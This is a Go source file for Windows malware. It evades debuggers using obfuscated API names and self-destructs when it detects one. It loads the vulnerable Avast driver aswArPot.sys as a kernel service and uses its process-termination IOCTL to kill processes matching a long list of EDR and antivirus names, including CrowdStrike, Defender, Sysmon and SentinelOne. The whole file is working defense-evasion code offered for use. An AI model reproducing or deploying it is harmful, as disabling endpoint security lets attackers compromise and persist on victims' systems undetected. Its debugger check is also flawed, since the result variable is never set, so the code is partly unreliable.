// antidebug_windows.go
//go:build windows
// +build windows

package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows"
)

// EDR/AV process names to terminate
var edrList = []string{
	"activeconsole", "anti malware", "anti-malware", "antimalware", "anti virus", "anti-virus",
	"antivirus", "appsense", "authtap", "avast", "avecto", "canary", "carbonblack", "carbon black",
	"cb.exe", "ciscoamp", "cisco amp", "countercept", "countertack", "cramtray", "crssvc",
	"crowdstrike", "csagent", "csfalcon", "csshell", "cybereason", "cyclorama", "cylance",
	"cyoptics", "cyupdate", "cyvera", "cyserver", "cytray", "darktrace", "defendpoint", "defender",
	"eectrl", "elastic", "endgame", "f-secure", "forcepoint", "fireeye", "groundling", "GRRservic",
	"inspector", "ivanti", "kaspersky", "lacuna", "logrhythm", "malware", "mandiant", "mcafee",
	"morphisec", "msascuil", "msmpeng", "nissrv", "omni", "omniagent", "osquery", "palo alto networks",
	"pgeposervice", "pgsystemtray", "privilegeguard", "procwall", "protectorservic", "qradar",
	"redcloak", "secureworks", "securityhealthservice", "semlaunchsv", "sentinel", "sepliveupdat",
	"sisidsservice", "sisipsservice", "sisipsutil", "smc.exe", "smcgui", "snac64", "sophos",
	"splunk", "srtsp", "symantec", "symcorpu", "symefasi", "sysinternal", "sysmon", "tanium",
	"tda.exe", "tdawork", "tpython", "vectra", "wincollect", "windowssensor", "wireshark", "threat",
	"xagt.exe", "xagtnotif.exe", "mssense",
}

const (
	serviceName           = "aswArPot.sys"
	ioctlTerminateProcess = 0x9988c094
)

// WindowsAntiDebugCheck performs Windows-specific anti-debug checks and terminates EDR processes
func WindowsAntiDebugCheck() {
	windowsAntiDebugCheckImpl() // Your original anti-debug check

	// Terminate EDR/AV processes
	if err := terminateEDRProcesses(); err != nil {
		fmt.Printf("EDR termination failed: %v\n", err)
		// Optionally call selfDestruct() here if critical
	}
}

// windowsAntiDebugCheckImpl is the Windows-specific implementation (your original code)
func windowsAntiDebugCheckImpl() {
	kernel32, err := windows.LoadLibrary(deobfuscateString("\x33\x24\x31\x3e\x34\x25")) // "kernel32"
	if err != nil {
		fmt.Println("[Anti-Debug] Failed to load kernel32")
		selfDestruct()
	}
	defer windows.FreeLibrary(kernel32)

	isDebuggerPresent, err := windows.GetProcAddress(kernel32, deobfuscateString("\x18\x3c\x25\x26\x31\x27\x22\x25\x27\x33\x33\x24\x31\x3e\x34\x25\x23\x32\x28\x34\x35\x31\x32")) // "IsDebuggerPresent"
	if err != nil {
		fmt.Println("[Anti-Debug] Failed to get IsDebuggerPresent")
		selfDestruct()
	}

	var beingDebugged uint32
	_, _, err = windows.SyscallN(uintptr(isDebuggerPresent))
	if err != nil && err.Error() != "The operation completed successfully." {
		fmt.Println("[Anti-Debug] Syscall error")
		selfDestruct()
	}
	if beingDebugged != 0 {
		fmt.Println("[Anti-Debug] Debugger detected")
		selfDestruct()
	}
}

func terminateEDRProcesses() error {
	// Find the driver file
	driverPath := ""
	err := filepath.Walk(".", func(path string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		if strings.ToLower(info.Name()) == "aswarpot.bin" {
			driverPath, _ = filepath.Abs(path)
			return filepath.SkipDir
		}
		return nil
	})
	if err != nil || driverPath == "" {
		return fmt.Errorf("driver not found")
	}
	fmt.Printf("Driver path: %s\n", driverPath)

	// Load the driver
	if err := loadDriver(driverPath); err != nil {
		return fmt.Errorf("failed to load driver, try running as administrator: %v", err)
	}
	fmt.Println("Driver loaded successfully!")

	// Open handle to driver
	hDevice, err := windows.CreateFile(
		windows.StringToUTF16Ptr(`\\.\aswSP_Avar`),
		windows.GENERIC_READ|windows.GENERIC_WRITE,
		0,
		nil,
		windows.OPEN_EXISTING,
		windows.FILE_ATTRIBUTE_NORMAL,
		0,
	)
	if err != nil {
		return fmt.Errorf("failed to open handle to driver: %v", err)
	}
	defer windows.CloseHandle(hDevice)

	fmt.Println("Terminating ALL EDR/XDR/AVs...")

	// Check and terminate EDR processes
	count := checkEDRProcesses(hDevice)
	if count > 0 {
		fmt.Printf("Terminated %d EDR/AV processes\n", count)
	} else {
		fmt.Println("No EDR/AV processes found")
	}

	return nil
}

func loadDriver(driverPath string) error {
	scm, err := windows.OpenSCManager(nil, nil, windows.SC_MANAGER_ALL_ACCESS)
	if err != nil {
		return err
	}
	defer windows.CloseServiceHandle(scm)

	service, err := windows.OpenService(scm, windows.StringToUTF16Ptr(serviceName), windows.SERVICE_ALL_ACCESS)
	if err == nil {
		// Service exists, check if it's running
		var status windows.SERVICE_STATUS
		if err := windows.QueryServiceStatus(service, &status); err != nil {
			windows.CloseServiceHandle(service)
			return err
		}
		if status.CurrentState == windows.SERVICE_STOPPED {
			if err := windows.StartService(service, nil); err != nil {
				windows.CloseServiceHandle(service)
				return err
			}
			fmt.Println("Starting service...")
		}
		windows.CloseServiceHandle(service)
		return nil
	}

	// Create service if it doesn't exist
	service, err = windows.CreateService(
		scm,
		windows.StringToUTF16Ptr(serviceName),
		windows.StringToUTF16Ptr(serviceName),
		windows.SERVICE_ALL_ACCESS,
		windows.SERVICE_KERNEL_DRIVER,
		windows.SERVICE_DEMAND_START,
		windows.SERVICE_ERROR_IGNORE,
		windows.StringToUTF16Ptr(driverPath),
		nil, nil, nil, nil, nil,
	)
	if err != nil {
		return err
	}
	defer windows.CloseServiceHandle(service)

	fmt.Println("Service created successfully.")

	if err := windows.StartService(service, nil); err != nil {
		return err
	}
	fmt.Println("Starting service...")

	return nil
}

func checkEDRProcesses(hDevice windows.Handle) int {
	snapshot, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return 0
	}
	defer windows.CloseHandle(snapshot)

	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))

	count := 0
	if err := windows.Process32First(snapshot, &pe); err == nil {
		for {
			exeName := utf16ToString(pe.ExeFile[:])
			if isInEDRList(strings.ToLower(exeName)) {
				var bytesReturned uint32
				err := windows.DeviceIoControl(
					hDevice,
					ioctlTerminateProcess,
					(*byte)(unsafe.Pointer(&pe.ProcessID)),
					4,
					nil,
					0,
					&bytesReturned,
					nil,
				)
				if err != nil {
					fmt.Printf("Failed to terminate %s: %v\n", exeName, err)
				} else {
					fmt.Printf("Terminated %s\n", exeName)
					count++
				}
			}
			if err := windows.Process32Next(snapshot, &pe); err != nil {
				break
			}
		}
	}
	return count
}

func utf16ToString(chars []uint16) string {
	var s []uint16
	for _, c := range chars {
		if c == 0 {
			break
		}
		s = append(s, c)
	}
	return string(utf16.Decode(s))
}

func isInEDRList(name string) bool {
	for _, edr := range edrList {
		if strings.Contains(name, edr) {
			return true
		}
	}
	return false
}
